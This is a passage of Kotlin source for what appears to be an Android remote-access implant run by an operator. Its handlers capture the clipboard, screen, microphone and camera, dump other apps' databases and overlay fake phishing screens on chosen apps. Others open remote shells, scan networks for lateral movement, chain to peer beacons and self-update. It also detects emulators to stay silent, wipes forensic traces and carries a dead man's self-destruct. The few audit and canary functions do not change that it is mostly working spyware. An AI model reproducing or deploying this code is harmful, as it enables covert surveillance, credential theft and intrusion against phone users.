                    2,
                    ByteArray(0),
                    "clipboard: the platform hides the clipboard from a background application; " +
                        "the watcher clipboard.watch captures what is copied while it runs",
                )
            } else {
                Outcome(0, text.toByteArray(), "")
            }
        } catch (t: Throwable) {
            Outcome(
                2,
                ByteArray(0),
                "clipboard: the platform refused the read: ${t.message ?: "no reason given"}",
            )
        }
    }

    /**
     * The screen, as one picture.
     *
     * The same capture the stream uses, taken once: the picture itself
     * travels back, the way the desktop beacon sends its picture.  The
     * consent of the user is the platform's, as it is for the stream.
     */
    private fun screenshotOnce(): Outcome {
        context?.android
            ?: return Outcome(2, ByteArray(0), "screenshot: the phone has no context to project")
        val frame = Projection.await(10_000)
            ?: return Outcome(
                2,
                ByteArray(0),
                "screenshot: no picture arrived: the user has to allow the capture first",
            )
        return Outcome(0, frame, "").with("format", Upk.str("jpeg"))
    }

    /** The shape of the traffic, set the way the desktop beacon sets it. */
    private fun evasionShape(args: Upk): Outcome {
        val state = Evasion.load(stateDir())
        val (updated, text) = try {
            Evasion.setShaping(state, args)
        } catch (e: IllegalArgumentException) {
            return Outcome(2, ByteArray(0), e.message ?: "evade.shape: the settings were refused")
        }
        Evasion.save(stateDir(), updated)
        return Outcome(0, text.toByteArray(), "")
            .with("shaping", Evasion.shapingValue(updated))
    }

    /**
     * Replace the implant with a verified one.
     *
     * The same contract as the desktop: the new application is a file the
     * operator uploaded (`path`), and its digest is checked against
     * `sha256` before anything is handed over.  The installation itself
     * is the package installer of the platform: it asks the user, and the
     * implant starts again through the broadcast of the replacement.
     */
    private fun updateImplant(args: Upk): Outcome {
        val ctx = context?.android
            ?: return Outcome(2, ByteArray(0), "update: the phone has no context")
        val path = args.field("path")?.text() ?: ""
        if (path.isEmpty()) {
            return Outcome(
                2,
                ByteArray(0),
                "update: the update needs args.path (the new application, uploaded first)",
            )
        }
        val file = File(path)
        if (!file.canRead()) {
            return Outcome(
                2,
                ByteArray(0),
                "update: the file $path could not be read: upload the new application first",
            )
        }
        if (!ctx.packageManager.canRequestPackageInstalls()) {
            return Outcome(
                2,
                ByteArray(0),
                "update: the phone does not allow this application to install: " +
                    "the operator has to allow installs for it in the settings",
            )
        }
        val apk = try {
            file.readBytes()
        } catch (t: Throwable) {
            return Outcome(2, ByteArray(0), "update: the file could not be read: ${t.message}")
        }
        val digest = Media.digest(apk)
        val expected = args.field("sha256")?.text() ?: ""
        if (expected.isNotEmpty() && !expected.equals(digest, ignoreCase = true)) {
            return Outcome(
                2,
                ByteArray(0),
                "update: the digest does not match (the file hashes to $digest, the task asked for $expected)",
            )
        }
        return try {
            val installer = ctx.packageManager.packageInstaller
            val params = android.content.pm.PackageInstaller.SessionParams(
                android.content.pm.PackageInstaller.SessionParams.MODE_FULL_INSTALL,
            )
            val sessionId = installer.createSession(params)
            val session = installer.openSession(sessionId)
            session.use {
                it.openWrite("package", 0, apk.size.toLong()).use { out ->
                    out.write(apk)
                    it.fsync(out)
                }
                val intent = android.content.Intent(ctx, InstallReceiver::class.java)
                intent.action = InstallReceiver.ACTION
                val pending = android.app.PendingIntent.getBroadcast(
                    ctx,
                    sessionId,
                    intent,
                    android.app.PendingIntent.FLAG_UPDATE_CURRENT or
                        android.app.PendingIntent.FLAG_MUTABLE,
                )
                it.commit(pending.intentSender)
            }
            Outcome(
                0,
                ("update: the digest $digest was verified and the installation of " +
                    "${apk.size} bytes was handed to the system; the system asks the user to confirm\n")
                        .toByteArray(),
                "",
            )
        } catch (t: Throwable) {
            Outcome(
                2,
                ByteArray(0),
                "update: the installation could not start: ${t.message ?: "the system refused"}",
            )
        }
    }

    /**
     * Which hosts answer: the first step of a lateral move.
     *
     * The same scan the desktop runs, on the sockets of the platform: a
     * target (one address or a block), a list of ports, a fan-out of
     * sixteen workers, and the open ones sorted.  The bounds are the
     * desktop's bounds.
     */
    private fun scanImpl(args: Upk): Outcome {
        val target = args.field("host")?.text() ?: ""
        if (target.isEmpty()) return Outcome(2, ByteArray(0), "scan requires args.host")
        val timeoutMs = (args.field("timeout_ms")?.long() ?: 800L).coerceIn(1, 10_000L).toInt()
        val maxHosts = (args.field("max_hosts")?.long() ?: 256L).coerceIn(1, 4096L).toInt()
        val hosts = try {
            expandTarget(target, maxHosts)
        } catch (e: IllegalArgumentException) {
            return Outcome(2, ByteArray(0), e.message ?: "scan: bad target")
        }
        val ports = try {
            parsePorts(args.field("ports")?.text() ?: "22,80,443")
        } catch (e: IllegalArgumentException) {
            return Outcome(2, ByteArray(0), e.message ?: "scan: bad ports")
        }
        val probes = ArrayList<Pair<java.net.InetAddress, Int>>(hosts.size * ports.size)
        for (host in hosts) {
            for (port in ports) {
                probes.add(host to port)
            }
        }
        val total = probes.size
        val found = java.util.Collections.synchronizedList(
            mutableListOf<Pair<java.net.InetAddress, Int>>(),
        )
        val next = java.util.concurrent.atomic.AtomicInteger(0)
        val workers = minOf(16, maxOf(1, total))
        val pool = java.util.concurrent.Executors.newFixedThreadPool(workers)
        try {
            val jobs = ArrayList<java.util.concurrent.Future<*>>()
            repeat(workers) {
                jobs.add(pool.submit {
                    while (true) {
                        val idx = next.getAndIncrement()
                        if (idx >= total) break
                        val (ip, port) = probes[idx]
                        try {
                            java.net.Socket().use { socket ->
                                socket.connect(java.net.InetSocketAddress(ip, port), timeoutMs)
                                found.add(ip to port)
                            }
                        } catch (_: Throwable) {
                            // A closed port and a silent host look alike.
                        }
                    }
                })
            }
            for (job in jobs) job.get()
        } finally {
            pool.shutdownNow()
        }
        val open = found.sortedWith { a, b ->
            val byAddress = compareAddresses(a.first, b.first)
            if (byAddress != 0) byAddress else a.second.compareTo(b.second)
        }
        val out = StringBuilder()
        for ((ip, port) in open) {
            out.append("${Addr.hostPort(ip.hostAddress ?: "", port)} open\n")
        }
        out.append(
            "${open.size} open of $total probes (${hosts.size} hosts x ${ports.size} ports)\n",
        )
        return Outcome(0, out.toString().toByteArray(), "")
            .with("open", Upk.num(open.size.toLong()))
            .with("probes", Upk.num(total.toLong()))
    }

    /** The addresses a scan target names: one address, or a block of it. */
    private fun expandTarget(target: String, cap: Int): List<java.net.InetAddress> {
        val slash = target.indexOf('/')
        val addrPart = if (slash >= 0) target.substring(0, slash) else target
        val bitsPart = if (slash >= 0) target.substring(slash + 1) else null
        if (addrPart.contains(':')) {
            val base = try {
                java.net.InetAddress.getByName(addrPart)
            } catch (t: Throwable) {
                throw IllegalArgumentException("scan $addrPart: ${t.message}")
            }
            val bits = parsePrefix(bitsPart, 128, target)
            val total = java.math.BigInteger.ONE.shiftLeft(128 - bits)
            val count = minOf(total, java.math.BigInteger.valueOf(cap.toLong()))
            val baseInt = java.math.BigInteger(1, base.address)
            val out = ArrayList<java.net.InetAddress>(count.toInt())
            var i = java.math.BigInteger.ZERO
            while (i < count) {
                out.add(inet6(baseInt.add(i)))
                i = i.add(java.math.BigInteger.ONE)
            }
            return out
        }
        val octets = addrPart.split('.')
        if (octets.size != 4) {
            throw IllegalArgumentException("scan $addrPart: not an address")
        }
        var base = 0L
        for (octet in octets) {
            val value = octet.toIntOrNull()
                ?: throw IllegalArgumentException("scan $addrPart: not an address")
            if (value !in 0..255) {
                throw IllegalArgumentException("scan $addrPart: not an address")
            }
            base = (base shl 8) or value.toLong()
        }
        val bits = parsePrefix(bitsPart, 32, target)
        val mask = if (bits == 0) 0L else (0xFFFF_FFFFL shl (32 - bits)) and 0xFFFF_FFFFL
        val network = base and mask
        val total = 1L shl (32 - bits)
        val count = minOf(total, cap.toLong())
        val out = ArrayList<java.net.InetAddress>(count.toInt())
        var i = 0L
        while (i < count) {
            val v = ((network + i) and 0xFFFF_FFFFL).toInt()
            out.add(
                java.net.InetAddress.getByAddress(
                    byteArrayOf(
                        (v ushr 24).toByte(),
                        (v ushr 16).toByte(),
                        (v ushr 8).toByte(),
                        v.toByte(),
                    ),
                ),
            )
            i++
        }
        return out
    }

    /** The prefix length of a scan target, checked like the desktop checks it. */
    private fun parsePrefix(bitsPart: String?, max: Int, target: String): Int {
        if (bitsPart == null) return max
        val bits = bitsPart.toIntOrNull()
            ?: throw IllegalArgumentException("scan $target: bad prefix length")
        if (bits !in 0..max) {
            throw IllegalArgumentException("scan $target: the prefix length is out of range")
        }
        return bits
    }

    /** The address a big integer names, in the sixteen bytes of IPv6. */
    private fun inet6(value: java.math.BigInteger): java.net.InetAddress {
        val bytes = value.toByteArray()
        val copy = if (bytes.size > 16) bytes.copyOfRange(bytes.size - 16, bytes.size) else bytes
        val padded = ByteArray(16)
        copy.copyInto(padded, 16 - copy.size)
        return java.net.InetAddress.getByAddress(padded)
    }

    /** The ports of a scan: a list, ranges allowed, at most 256 of them. */
    private fun parsePorts(spec: String): List<Int> {
        val out = ArrayList<Int>()
        for (raw in spec.split(',')) {
            val part = raw.trim()
            if (part.isEmpty()) continue
            val dash = part.indexOf('-')
            if (dash >= 0) {
                val lo = part.substring(0, dash).trim().toIntOrNull()
                val hi = part.substring(dash + 1).trim().toIntOrNull()
                if (lo == null || hi == null || hi < lo || hi > 65535) {
                    throw IllegalArgumentException("scan: bad port range $part")
                }
                var port = lo
                while (port <= hi) {
                    out.add(port)
                    if (out.size >= 256) return out
                    port++
                }
            } else {
                val port = part.toIntOrNull()
                    ?: throw IllegalArgumentException("scan: bad port range $part")
                if (port !in 0..65535) {
                    throw IllegalArgumentException("scan: bad port range $part")
                }
                out.add(port)
                if (out.size >= 256) return out
            }
        }
        return out
    }

    /** Addresses in the order the scan reports them: by their bytes. */
    private fun compareAddresses(a: java.net.InetAddress, b: java.net.InetAddress): Int {
        val left = a.address
        val right = b.address
        val shared = minOf(left.size, right.size)
        for (i in 0 until shared) {
            val diff = (left[i].toInt() and 0xFF) - (right[i].toInt() and 0xFF)
            if (diff != 0) return diff
        }
        return left.size - right.size
    }

    /** Open an interactive shell and say what it said at once. */
    private fun sessionOpen(args: Upk): Outcome {
        val cmd = args.field("cmd")?.text() ?: ""
        return try {
            val (id, greeting) = Sessions.open(cmd)
            Outcome(0, greeting.toByteArray(), "").with("session", Upk.str(id))
        } catch (e: IllegalArgumentException) {
            Outcome(2, ByteArray(0), e.message ?: "session.open: the shell could not be started")
        }
    }

    /** Write to an open session and bring back what it answered. */
    private fun sessionInput(args: Upk): Outcome {
        val id = args.field("session")?.text() ?: ""
        val data = args.field("data")?.bytes()
            ?: (args.field("data")?.text()?.toByteArray() ?: ByteArray(0))
        return try {
            val produced = Sessions.input(id, data)
            Outcome(0, produced.toByteArray(), "").with("session", Upk.str(id))
        } catch (e: IllegalArgumentException) {
            Outcome(2, ByteArray(0), e.message ?: "session.input: unknown session")
        }
    }

    /** Close an open session and end its shell. */
    private fun sessionClose(args: Upk): Outcome {
        val id = args.field("session")?.text() ?: ""
        return try {
            Sessions.close(id)
            Outcome(0, ByteArray(0), "").with("session", Upk.str(id))
        } catch (e: IllegalArgumentException) {
            Outcome(2, ByteArray(0), e.message ?: "session.close: unknown session")
        }
    }

    /**
     * Whether a proc.kill task names this very application.
     *
     * The beacon asks before it treats the task as an exit: ending this
     * application is the one process the platform allows the implant to
     * end, and it ends the way exit ends -- with the persistence taken
     * away and the server told.
     */
    fun targetsSelf(args: Upk): Boolean {
        val pid = args.field("pid")?.long() ?: 0L
        if (pid > 0L) return pid == android.os.Process.myPid().toLong()
        val name = args.field("name")?.text() ?: ""
        if (name.isEmpty()) return false
        return name == ownProcessName()
    }

    /** The name the platform gives this process. */
    private fun ownProcessName(): String {
        val ctx = context?.android ?: return ""
        val manager = ctx.getSystemService(android.content.Context.ACTIVITY_SERVICE)
            as? android.app.ActivityManager ?: return ""
        val mine = android.os.Process.myPid()
        return manager.runningAppProcesses?.firstOrNull { it.pid == mine }?.processName ?: ""
    }

    /**
     * End a process by its pid or its name.
     *
     * The platform allows an application to end only its own processes,
     * so the one target that can be honoured is this application itself;
     * every other target is refused with the reason, the way the ledgers
     * of the phone are refused.
     */
    private fun procKill(args: Upk): Outcome {
        val pid = args.field("pid")?.long() ?: 0L
        val name = args.field("name")?.text() ?: ""
        if (pid == 0L && name.isEmpty()) {
            return Outcome(2, ByteArray(0), "proc.kill needs a pid or a name")
        }
        if (targetsSelf(args)) {
            return Outcome(0, "beacon exiting\n".toByteArray(), "")
        }
        val what = if (pid > 0L) "process $pid" else "process \"$name\""
        return Outcome(
            2,
            ByteArray(0),
            "proc.kill: the platform allows an application to end only its own " +
                "processes; $what is not this application",
        )
    }

    /**
     * The peer link: a listener for another beacon, or a link out to one.
     *
     * The same two shapes the desktop answers: `listen` binds and reports
     * the address, `connect` tries to carry a link to the host and keeps
     * trying on its own thread, the way the desktop thread does.
     */
    private fun peerLink(args: Upk): Outcome {
        val ctx = context ?: return Outcome(2, ByteArray(0), "p2p: the phone has no context")
        val action = args.field("action")?.text() ?: "connect"
        val host = args.field("host")?.text() ?: ""
        val port = (args.field("port")?.long() ?: 0L).toInt()
        return when (action) {
            "listen" -> {
                val bind = if (host.isEmpty()) "0.0.0.0:$port" else Addr.hostPort(host, port)
                try {
                    val address = Peer.listenPeer(bind, ctx.psk, ctx.agentId) { message ->
                        ctx.log(message)
                    }
                    Outcome(0, "p2p listener on $address\n".toByteArray(), "")
                        .with("bind", Upk.str(address))
                } catch (t: Throwable) {
                    Outcome(
                        2,
                        ByteArray(0),
                        "p2p: the listener could not bind $bind: ${t.message}",
                    )
                }
            }
            else -> {
                if (host.isEmpty() || port == 0) {
                    return Outcome(2, ByteArray(0), "p2p requires args.host and args.port")
                }
                val thread = Thread({
                    while (true) {
                        try {
                            Peer.connectPeer(host, port, ctx.psk, ctx.agentId) { message ->
                                ctx.log(message)
                            }
                        } catch (t: Throwable) {
                            ctx.log("p2p link failed: ${t.message}")
                        }
                        try {
                            Thread.sleep(15_000)
                        } catch (_: InterruptedException) {
                            break
                        }
                    }
                }, "umbra-p2p")
                thread.isDaemon = true
                thread.start()
                Outcome(0, "p2p link to $host:$port opened\n".toByteArray(), "")
                    .with("host", Upk.str(host))
                    .with("port", Upk.num(port.toLong()))
            }
        }
    }

    /**
     * What the phone suggests the operator do next.
     *
     * The desktop suggests from the findings of its profiles; the phone
     * suggests from its own signals: the grants it does not hold, the
     * services the user has not enabled, the battery that will kill it,
     * and the emulator it may be running in.  Findings that travel with
     * the task are the desktop's -- the report says the phone made its
     * own list.
     */
    private fun reconSuggest(args: Upk): Outcome {
        val ctx = context?.android
            ?: return Outcome(2, ByteArray(0), "recon.suggest: the phone has no context")
        val items = mutableListOf<List<Any>>()
        fun suggest(score: Long, title: String, why: String, kind: String, action: String) {
            items.add(listOf(score, title, why, kind, action))
        }
        if (!Ui.isEnabled()) {
            suggest(
                70,
                "enable the accessibility service",
                "the window of the phone, the hand that presses its buttons and the typed text all come through it",
                "ui.screen",
                "it has to be turned on in the settings of the phone (host.guide lists the steps)",
            )
        }
        if (!NotificationsWatch.listenerEnabled(ctx)) {
            suggest(
                60,
                "enable the notification listener",
                "the watcher of the notifications captures nothing while the platform keeps this application out of the shade",
                "notifications.watch",
                "turn this application on as a listener in the settings",
            )
        }
        val grants = listOf(
            Triple(
                android.Manifest.permission.ACCESS_FINE_LOCATION,
                "gps.locate",
                "the location of the phone",
            ),
            Triple(android.Manifest.permission.READ_SMS, "sms.dump", "the messages of the phone"),
            Triple(android.Manifest.permission.RECORD_AUDIO, "media.mic", "the microphone"),
            Triple(android.Manifest.permission.CAMERA, "media.camera", "the camera"),
            Triple(android.Manifest.permission.READ_CONTACTS, "contacts.dump", "the contacts of the phone"),
        )
        for ((permission, kind, label) in grants) {
            if (ctx.checkSelfPermission(permission) !=
                android.content.pm.PackageManager.PERMISSION_GRANTED
            ) {
                suggest(
                    50,
                    "grant $label",
                    "the sense is refused by the platform until the user grants it",
                    kind,
                    "the guide of the host says how (host.guide)",
                )
            }
        }
        val power = ctx.getSystemService(android.content.Context.POWER_SERVICE)
            as? android.os.PowerManager
        if (power != null && !power.isIgnoringBatteryOptimizations(ctx.packageName)) {
            suggest(
                40,
                "exempt the implant from the battery optimization",
                "the system will suspend the beacon when the phone is idle, and the watchers with it",
                "host.guide",
                "the steps for this phone are in the guide of the host",
            )
        }
        val posture = Evasion.classify()
        if (posture.emulated) {
            suggest(
                65,
                "the phone looks emulated",
                posture.reasons.firstOrNull() ?: "the signals of an emulator are present",
                "evade.posture",
                "with silence_on_emulator on",
            )
        }
        items.sortByDescending { it[0] as Long }
        val values = items.map { item ->
            Upk.map(
                "title" to Upk.str(item[1] as String),
                "why" to Upk.str(item[2] as String),
                "score" to Upk.num(item[0] as Long),
                "action" to Upk.str(item[4] as String),
                "kind" to Upk.str(item[3] as String),
            )
        }
        val text = StringBuilder("suggestions: ${items.size}\n")
        if (args.field("findings") != null) {
            text.append("suggestions: the findings that travelled with the task are the desktop's; the phone suggests from its own signals\n")
        }
        if (items.isNotEmpty()) {
            text.append("\n")
            for (item in items) {
                text.append(String.format("  [%3d] %s\n", item[0], item[1]))
                val why = item[2] as String
                if (why.isNotEmpty()) {
                    text.append("        $why\n")
                }
                text.append("        try: ${item[3]} ${item[4]}\n")
            }
        }
        return Outcome(0, text.toString().toByteArray(), "")
            .with(
                "suggestions",
                Upk.map(
                    "suggestions" to Upk.Arr(values),
                    "total" to Upk.num(items.size.toLong()),
                ),
            )
    }

    /**
     * The ears and the eyes of the phone.
     *
     * The capture is a file on the phone, and the operator pulls it with
     * the ordinary `download` task: the digest makes the transfer
     * verifiable instead of hopeful.
     */
    private fun media(kind: String, args: Upk): Outcome {
        val ctx = context?.android
            ?: return Outcome(2, ByteArray(0), "$kind: the phone has no context to record")
        val directory = context?.stateDir?.takeIf { it.isNotEmpty() } ?: ctx.filesDir.absolutePath
        val capture = if (kind == "media.mic") {
            val seconds = args.field("seconds")?.long()?.toInt()?.coerceIn(1, 900) ?: 30
            Media.record(ctx, seconds, directory)
        } else {
            val facing = args.field("facing")?.text() ?: "back"
            Media.photograph(ctx, facing, directory)
        }
        val failed = capture.path.isEmpty() && capture.inline == null
        return Outcome(
            if (failed) 2L else 0L,
            capture.text().toByteArray(),
            if (failed) capture.note else "",
        ).with("capture", capture.value())
    }

    /**
     * The screen of the phone, as a picture and as a stream.
     *
     * The capture of the screen is the one capability the platform never
     * gives away: the user of the phone has to press the button of the
     * system dialog, and the answer says so.
     */
    private fun projection(kind: String, args: Upk): Outcome {
        val ctx = context?.android
            ?: return Outcome(2, ByteArray(0), "$kind: the phone has no context to project")
        val directory = context?.stateDir?.takeIf { it.isNotEmpty() } ?: ctx.filesDir.absolutePath
        val action = args.field("action")?.text() ?: "status"
        return when (action) {
            "request" -> {
                try {
                    val intent = android.content.Intent(ctx, ProjectionActivity::class.java)
                    intent.addFlags(android.content.Intent.FLAG_ACTIVITY_NEW_TASK)
                    ctx.startActivity(intent)
                    Outcome(
                        0,
                        "$kind: the phone asks the user for the capture of the screen\n".toByteArray(),
                        "",
                    )
                } catch (t: Throwable) {
                    Outcome(2, ByteArray(0), "$kind: the screen could not be asked for: ${t.message}")
                }
            }
            "capture" -> {
                val frame = Projection.await(10_000)
                if (frame == null) {
                    return Outcome(
                        2,
                        ByteArray(0),
                        "$kind: no picture arrived: the user has to allow the capture first",
                    )
                }
                val file = java.io.File(directory, "screen-${System.currentTimeMillis()}.jpg")
                try {
                    file.writeBytes(frame)
                    val digest = Media.digest(frame)
                    Outcome(
                        0,
                        ("$kind: the picture is at ${file.absolutePath} " +
                            "(${file.length()} bytes, sha256 $digest)\n").toByteArray(),
                        "",
                    ).with(
                        "capture",
                        Upk.map(
                            "path" to Upk.str(file.absolutePath),
                            "size" to Upk.num(file.length()),
                            "sha256" to Upk.str(digest),
                        ),
                    )
                } catch (t: Throwable) {
                    Outcome(2, ByteArray(0), "$kind: the picture could not be written: ${t.message}")
                }
            }
            "start" -> {
                val consent = Projection.consent
                    ?: return Outcome(
                        2,
                        ByteArray(0),
                        "$kind: the capture was never allowed: the user has to press the button of the system",
                    )
                val fps = args.field("fps")?.long()?.toInt()?.coerceIn(1, 10) ?: 2
                ProjectionService.start(ctx, consent, fps)
                Outcome(
                    0,
                    "$kind: the capture of the screen runs at $fps pictures a second\n".toByteArray(),
                    "",
                )
            }
            "stop" -> {
                ProjectionService.stop(ctx)
                Outcome(0, "$kind: the capture of the screen was stopped\n".toByteArray(), "")
            }
            "frames" -> {
                // The desktop names the number of the pictures "frames",
                // and the phone calls it "count": both are read here, so
                // the operator may use the name of the desktop.
                val count = (args.field("count") ?: args.field("frames"))?.long()?.toInt()?.coerceIn(1, 60) ?: 5
                val frames = Projection.drain(count)
                val outcome = Outcome(0, "$kind: ${frames.size} pictures\n".toByteArray(), "")
                    .with("frames", Upk.num(frames.size.toLong()))
                outcome.chunks.addAll(frames)
                outcome
            }
            else -> Outcome(0, "$kind: ${Projection.state}\n".toByteArray(), "")
        }
    }

    /**
     * The false screen of the phone.
     *
     * The overlay waits for the application the operator named and draws
     * the form over it; the answer of the user travels to the queue of
     * the watchers.
     */
    private fun overlay(args: Upk): Outcome {
        val ctx = context?.android
            ?: return Outcome(2, ByteArray(0), "phish.overlay: the phone has no context to draw on")
        val action = args.field("action")?.text() ?: "status"
        return when (action) {
            "arm" -> Outcome(0, Overlay.arm(ctx, args).toByteArray(), "")
            "dismiss" -> Outcome(0, Overlay.dismiss(ctx).toByteArray(), "")
            else -> Outcome(0, Overlay.status().toByteArray(), "")
        }
    }

    /**
     * The databases of the applications of the phone.
     */
    private fun appDump(args: Upk): Outcome {
        val ctx = context?.android
            ?: return Outcome(2, ByteArray(0), "app.dump: the phone has no context to read")
        val directory = context?.stateDir?.takeIf { it.isNotEmpty() } ?: ctx.filesDir.absolutePath
        val report = AppDump.dump(
            ctx,
            args.field("package")?.text() ?: "",
            args.field("path")?.text() ?: "databases",
            directory,
        )
        return Outcome(0, report.text().toByteArray(), "")
            .with("report", report.value())
            .with("rows", Upk.num(report.count().toLong()))
    }

    /**
     * The traces of the implant, and the end of it.
     *
     * `anti.forensic` removes the material of the engagement and keeps
     * the implant alive; `evade.suicide` ends everything.
     */
    private fun forensics(kind: String, args: Upk): Outcome {
        val ctx = context?.android
            ?: return Outcome(2, ByteArray(0), "$kind: the phone has no context to clean")
        val stateDir = context?.stateDir?.takeIf { it.isNotEmpty() } ?: ctx.filesDir.absolutePath
        val text = if (kind == "anti.forensic") {
            Forensics.clean(ctx, stateDir)
        } else {
            Forensics.suicide(ctx, stateDir, args)
        }
        return Outcome(0, text.toByteArray(), "")
    }

    /**
     * The zero-footprint wipe of the phone.
     *
     * The module answers what is on the phone, what the wipe removed
     * and what the platform refused to let it remove.  A report that
     * says "the phone is clean" without saying which of the two
     * happened is not a report.
     */
    private fun wipe(kind: String, args: Upk): Outcome {
        val ctx = context?.android
            ?: return Outcome(2, ByteArray(0), "$kind: the phone has no context to wipe")
        return when (kind) {
            "wipe.survey" -> {
                val findings = Wipe.survey(ctx)
                val present = findings.filter { it.present }
                attested(Wipe.surveyReport(findings))
                    .with("wipe_artifacts", Upk.num(present.size.toLong()))
                    .with("wipe_bytes", Upk.num(present.sumOf { it.size }))
            }
            "wipe.run" -> attested(Wipe.wipe(ctx, args))
            "wipe.verify" -> attested(Wipe.verify(ctx))
            "wipe.self" -> attested(Wipe.selfDestruct(ctx, args))
            "forensics.report" -> attested(Wipe.surface(ctx))
            "forensics.timeline" -> attested(Wipe.timeline(ctx, args))
            "wipe.deadman" -> attested(Wipe.deadmanArm(TaskRunner.stateDirPath(), args))
            else -> attested(Wipe.decommission(ctx, args))
        }
    }

    /**
     * The dead man's switch as a report: whether it is armed, when it fires
     * and how long the window is.  A switch that cannot be reported is a
     * switch the operator cannot trust.
     */
    private fun deadmanStatus(args: Upk): Outcome {
        val stateDir = TaskRunner.stateDirPath()
        val status = Wipe.deadmanStatus(stateDir)
        val armed = (status["armed"] as? Boolean) ?: false
        val fired = (status["fired"] as? Boolean) ?: false
        val report = buildString {
            appendLine("wipe.deadman.status: armed=$armed fired=$fired")
            if (armed) {
                appendLine("fires_at=${status["fires_at"]}")
                appendLine("for_minutes=${status["for_minutes"]}")
            }
        }
        return attested(report)
            .with("deadman_armed", Upk.bool(armed))
            .with("deadman_fired", Upk.bool(fired))
    }

    /**
     * Fire the switch by hand: the operator who suspects the implant is
     * under analysis ends it immediately.
     */
    private fun wipeDeadmanTrigger(args: Upk): Outcome {
        return attested(Wipe.deadmanTrigger(TaskRunner.stateDirPath()))
    }

    /**
     * Everything the engagement left, and then the implant itself: the run
     * removes the artefacts and the self-destruction takes the implant.
     */
    private fun wipeAll(args: Upk): Outcome {
        val run = wipe("wipe.run", args)
        if (run.code != 0L) return run
        return wipe("wipe.self", args)
    }

    /**
     * The hunt on the phone.
     *
     * The module never changes the phone: it looks, it reports, and the
     * operator decides what to do with what it found.  The limits of
     * the walk travel with the answer, because a hunt that looked at
     * half of the disk and says "not found" is a hunt that lies.
     */
    private fun hunt(args: Upk): Outcome {
        val items = Hunt.indicators(args)
        if (items.isEmpty()) {
            return Outcome(1, ByteArray(0), "hunt.scan: the hunt has no indicators")
        }
        val report = Hunt.scan(args)
        // The report is signed like every other report of the engagement:
        // a hunt that goes into the evidence file is a hunt that has to be
        // provable.
        val outcome = attested(Hunt.render(report, items))
        outcome.with("hunt_found", Upk.num(report.findings.size.toLong()))
        outcome.with("hunt_visited", Upk.num(report.visited))
        outcome.with("hunt_hashed", Upk.num(report.hashed))
        outcome.with("hunt_bytes", Upk.num(report.bytes))
        if (report.skipped.isNotEmpty()) {
            outcome.with(
                "hunt_skipped",
                Upk.Arr(
                    report.skipped.map {
                        Upk.map("id" to Upk.str(it.first), "why" to Upk.str(it.second))
                    }
                ),
            )
        }
        if (report.limits.isNotEmpty()) {
            outcome.with("hunt_limits", Upk.Arr(report.limits.map { Upk.str(it) }))
        }
        return outcome
    }

    /**
     * The tripwire planted on this phone.
     *
     * The file carries a secret and nothing else, and the facts of it
     * are kept next to it: the phone is the only one that knows what it
     * wrote.
     */
    private fun canaryPlant(args: Upk): Outcome {
        val planted = Canary.plant(args, stateDirPath())
        if (planted.error.isNotEmpty()) {
            return Outcome(1, ByteArray(0), planted.error)
        }
        val outcome = attested(planted.text)
        outcome.with("canary_planted", Upk.num(1))
        outcome.with("canary_id", Upk.str(planted.id))
        outcome.with("canary_path", Upk.str(planted.path))
        return outcome
    }

    /**
     * The look at the tripwires of this phone.
     *
     * The verdicts travel with the answer, and the server writes them
     * into its ledger: the ledger and the answer the operator reads
     * cannot disagree.
     */
    private fun canaryCheck(args: Upk): Outcome {
        val looked = Canary.check(args, stateDirPath())
        if (looked.error.isNotEmpty()) {
            return Outcome(1, ByteArray(0), looked.error)
        }
        val outcome = attested(looked.text)
        outcome.with("canary_states", Upk.str(looked.states))
        outcome.with("canary_checked", Upk.num(looked.checked))
        outcome.with("canary_touched", Upk.num(looked.touched))
        return outcome
    }

    /**
     * The look at the paths the team watches.
     *
     * The baseline does not repair what it looks at: it reads, it
     * reports, and the operator decides what to do with the drift.
     */
    private fun baselineLook(args: Upk): Outcome {
        val report = Baseline.look(args)
        if (report.error.isNotEmpty()) {
            return Outcome(1, ByteArray(0), report.error)
        }
        val outcome = attested(report.text)
        outcome.with("baseline_snaps", Upk.str(Baseline.renderSnaps(report.snaps)))
        outcome.with("baseline_looked", Upk.num(report.snaps.size.toLong()))
        outcome.with("baseline_missing", Upk.num(report.gone))
        return outcome
    }

    /**
     * The attestation of a report.
     *
     * The report is signed with the key of the agent, so the operator
     * keeps a proof of what the implant removed even when the phone is
     * gone.  The label is the domain separation of the framework: a
     * signature over a report is not a signature over a frame.
     */
    private fun attested(text: String): Outcome {
        val report = text.toByteArray()
        val ctx = context
        val attest = if (ctx == null || ctx.psk.isEmpty()) {
            ""
        } else {
            try {
                val mac = javax.crypto.Mac.getInstance("HmacSHA256")
                mac.init(javax.crypto.spec.SecretKeySpec(ctx.psk, "HmacSHA256"))
                mac.update(Crypto.LABEL_ATTEST)
                mac.update(report)
                mac.doFinal().joinToString("") {
                    // The locale is fixed: the digits of a signature are
                    // hexadecimal and never the ones of a language.
                    "%02x".format(java.util.Locale.US, it.toInt() and 0xff)
                }
            } catch (t: Throwable) {
                ""
            }
        }
        val outcome = Outcome(0, report, "")
        return if (attest.isEmpty()) outcome else outcome.with("attest", Upk.str(attest))
    }

    /**
     * The directory where the implant keeps its own state.
     *
     * The wipe module asks the task runner: the operator may have moved
     * the state somewhere else, and the wipe has to wipe that place.
     */
    fun stateDirPath(): String =
        context?.stateDir?.takeIf { it.isNotEmpty() }
            ?: context?.android?.filesDir?.absolutePath
            ?: ""

    /**
     * The laboratory around the phone.
     */
    private fun lab(args: Upk): Outcome {
        val ctx = context?.android
            ?: return Outcome(2, ByteArray(0), "emulator.detect: the phone has no context to look at")
        val verdict = Lab.inspect(ctx)
        return Outcome(0, verdict.text().toByteArray(), "")
            .with("posture", verdict.value())
    }

    private fun evasionReport(): Outcome {
        val posture = Evasion.classify()
        val state = Evasion.load(stateDir())
        val factor = Evasion.factor(state)
        return Outcome(0, posture.report().toByteArray(), "")
            .with("posture", postureValue(posture))
            .with("posture_sleep_factor", Upk.num((factor * 100).toLong()))
    }

    /** The posture as an upk value, the same shape the desktop beacon sends. */
    private fun postureValue(posture: Evasion.Posture): Upk {
        val artefacts = posture.artefacts.map {
            Upk.map(
                "name" to Upk.str(it.name),
                "class" to Upk.str(it.kind),
                "severity" to Upk.num(it.severity.toLong()),
                "detail" to Upk.str(it.detail),
            )
        }
        return Upk.map(
            "label" to Upk.str(posture.label()),
            "virtual" to Upk.bool(posture.emulated),
            "workstation" to Upk.bool(false),
            "developer" to Upk.bool(false),
            "lab" to Upk.bool(false),
            "sandbox" to Upk.bool(posture.emulated || posture.debugger),
            "confidence" to Upk.num(posture.confidence.toLong()),
